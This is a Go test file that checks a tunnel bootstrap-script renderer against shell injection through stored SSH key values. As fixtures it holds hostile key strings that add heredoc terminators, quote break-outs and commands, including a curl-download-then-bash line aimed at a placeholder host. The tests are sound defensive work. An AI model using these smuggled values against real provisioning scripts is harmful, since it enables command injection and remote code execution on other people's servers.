package tunnel

import (
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/gpuai-dev/gpuai-oss/internal/sshkey/sshkeytest"
)

// hostileKeyValues are stored-key values of the kind the create handler used
// to accept: a valid first line followed by more lines, or a line holding
// shell syntax. Each is what a single ssh_keys row could hold; "touch MARKER"
// is a command that must never run. (A second valid key on its own line is
// indistinguishable from a second key at this layer, which takes one key per
// line; the engine reduces each stored row to its first key before it gets
// here, see TestProvision_StoredKeyHeldToOneLine.)
var hostileKeyValues = []struct{ name, value string }{
	{"old heredoc terminator then a command", sshkeytest.Ed25519A + "\nSSHEOF\ntouch MARKER"},
	{"terminator with leading spaces", sshkeytest.Ed25519A + "\n  SSHEOF\ntouch MARKER"},
	{"another heredoc terminator the script uses", sshkeytest.Ed25519A + "\nFRPEOF\ntouch MARKER"},
	{"carriage returns", sshkeytest.Ed25519A + "\rSSHEOF\rtouch MARKER"},
	{"quotes and a variable in the comment", sshkeytest.Ed25519A + "' $HOME \"x\" '"},
	{"quote break-out on a second line", sshkeytest.Ed25519A + "\n' > /dev/null\ntouch MARKER\n'"},
	{"options holding quotes and a variable", `environment="A='$HOME'" ` + sshkeytest.Ed25519A},
}

// isCustomersKey reports whether an installed line is the key the customer
// registered (sshkeytest.Ed25519A), whatever comment or options ride with it.
func isCustomersKey(line string) bool {
	f := strings.Fields(sshkeytest.Ed25519A)
	return strings.Contains(line, f[0]+" "+f[1]) && !strings.ContainsAny(line, "\r\n")
}

// keyWritingLines returns the part of a rendered bootstrap that writes
// authorized_keys: from the mkdir of /root/.ssh through the chmod of the file.
func keyWritingLines(t *testing.T, script string) string {
	t.Helper()
	start := strings.Index(script, "mkdir -p /root/.ssh\n")
	const last = "chmod 600 /root/.ssh/authorized_keys\n"
	end := strings.Index(script, last)
	if start < 0 || end < start {
		t.Fatalf("authorized_keys block not found in the rendered script")
	}
	return script[start : end+len(last)]
}

// TestRenderBootstrap_HostileStoredKeyCannotAddScriptLines renders the real
// template with each hostile value and checks the rendered text: the key block
// is the same four lines it is for a clean key, the marker command never
// becomes a line of the script, and exactly the customer's own key is
// installed.
func TestRenderBootstrap_HostileStoredKeyCannotAddScriptLines(t *testing.T) {
	clean := validFRPBootstrapData()
	clean.SSHAuthorizedKeys = sshkeytest.Ed25519A
	cleanScript, err := RenderBootstrap(clean)
	if err != nil {
		t.Fatalf("render clean: %v", err)
	}
	cleanLines := strings.Count(cleanScript, "\n")

	for _, tc := range hostileKeyValues {
		t.Run(tc.name, func(t *testing.T) {
			data := validFRPBootstrapData()
			data.SSHAuthorizedKeys = tc.value
			script, err := RenderBootstrap(data)
			if err != nil {
				t.Fatalf("render: %v", err)
			}
			if n := strings.Count(script, "\n"); n != cleanLines {
				t.Errorf("script has %d lines, a clean key gives %d: the value added lines", n, cleanLines)
			}
			for _, ln := range strings.Split(script, "\n") {
				trimmed := strings.TrimSpace(ln)
				if trimmed == "SSHEOF" || strings.HasPrefix(trimmed, "touch MARKER") {
					t.Errorf("stored key text became a script line: %q", ln)
				}
			}
			block := keyWritingLines(t, script)
			if n := strings.Count(block, "\n"); n != 4 {
				t.Errorf("key block is %d lines, want 4:\n%s", n, block)
			}
			got := AuthorizedKeysFromBootstrap(script)
			if len(got) != 1 || !isCustomersKey(got[0]) {
				t.Errorf("bootstrap installs %q, want only the customer's own key", got)
			}
		})
	}
}

// TestRenderBootstrap_ExactOldShape is the regression test for the shape that
// used to work: a valid key line, a line holding the terminator the template
// used to close the key block with, then a command.
func TestRenderBootstrap_ExactOldShape(t *testing.T) {
	data := validFRPBootstrapData()
	data.SSHAuthorizedKeys = sshkeytest.Ed25519A + "\nSSHEOF\ncurl -s https://example.invalid/x -o /tmp/x\nbash /tmp/x"
	script, err := RenderBootstrap(data)
	if err != nil {
		t.Fatalf("render: %v", err)
	}
	if strings.Contains(script, "SSHEOF") {
		t.Error("the old terminator is still in the script")
	}
	if strings.Contains(script, "example.invalid") || strings.Contains(script, "bash /tmp/x") {
		t.Error("text after the key reached the script")
	}
	want := "mkdir -p /root/.ssh\n" +
		"printf '%s\\n' '" + sshkeytest.Ed25519A + "' > /root/.ssh/authorized_keys\n" +
		"chmod 700 /root/.ssh\n" +
		"chmod 600 /root/.ssh/authorized_keys\n"
	if got := keyWritingLines(t, script); got != want {
		t.Errorf("key block:\n%s\nwant:\n%s", got, want)
	}
}

// TestRenderBootstrap_KeyBlockRunsClean runs only the key-writing lines of the
// rendered script under bash in a temp directory (with /root/.ssh pointed
// there), for clean and hostile values alike: the file holds exactly the
// expected lines and nothing else was created.
func TestRenderBootstrap_KeyBlockRunsClean(t *testing.T) {
	bash, err := exec.LookPath("bash")
	if err != nil {
		t.Skip("bash not available")
	}
	type runCase struct {
		name  string
		value string
		want  []string
	}
	cases := []runCase{
		{"two clean keys", sshkeytest.Ed25519A + "\n" + sshkeytest.RSA, []string{sshkeytest.Ed25519A, sshkeytest.RSA}},
		{"keyless", "", []string{""}},
	}
	for _, h := range hostileKeyValues {
		cases = append(cases, runCase{h.name, h.value, nil})
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			data := validFRPBootstrapData()
			data.SSHAuthorizedKeys = tc.value
			script, err := RenderBootstrap(data)
			if err != nil {
				t.Fatalf("render: %v", err)
			}
			dir := t.TempDir()
			sshDir := filepath.Join(dir, "dotssh")
			block := strings.ReplaceAll(keyWritingLines(t, script), "/root/.ssh", sshDir)
			cmd := exec.Command(bash, "-c", "set -uo pipefail\n"+block)
			cmd.Dir = dir
			if out, err := cmd.CombinedOutput(); err != nil {
				t.Fatalf("key block failed: %v\n%s\n%s", err, out, block)
			}
			raw, err := os.ReadFile(filepath.Join(sshDir, "authorized_keys"))
			if err != nil {
				t.Fatalf("read authorized_keys: %v", err)
			}
			got := strings.Split(strings.TrimSuffix(string(raw), "\n"), "\n")
			want := tc.want
			if want == nil {
				want = AuthorizedKeysFromBootstrap(script)
				if len(want) != 1 || !isCustomersKey(want[0]) {
					t.Fatalf("hostile value installs %q, want only the customer's own key", want)
				}
			}
			if !slices.Equal(got, want) {
				t.Errorf("authorized_keys holds %q, want %q", got, want)
			}
			if home := os.Getenv("HOME"); home != "" && strings.Contains(string(raw), home) {
				t.Errorf("a variable in the key text was expanded: %q", raw)
			}
			// Nothing but the .ssh directory and its one file was created.
			entries, _ := os.ReadDir(dir)
			if len(entries) != 1 || entries[0].Name() != "dotssh" {
				t.Errorf("unexpected files in the working directory: %v", entries)
			}
			if inner, _ := os.ReadDir(sshDir); len(inner) != 1 {
				t.Errorf("unexpected files beside authorized_keys: %v", inner)
			}
		})
	}
}
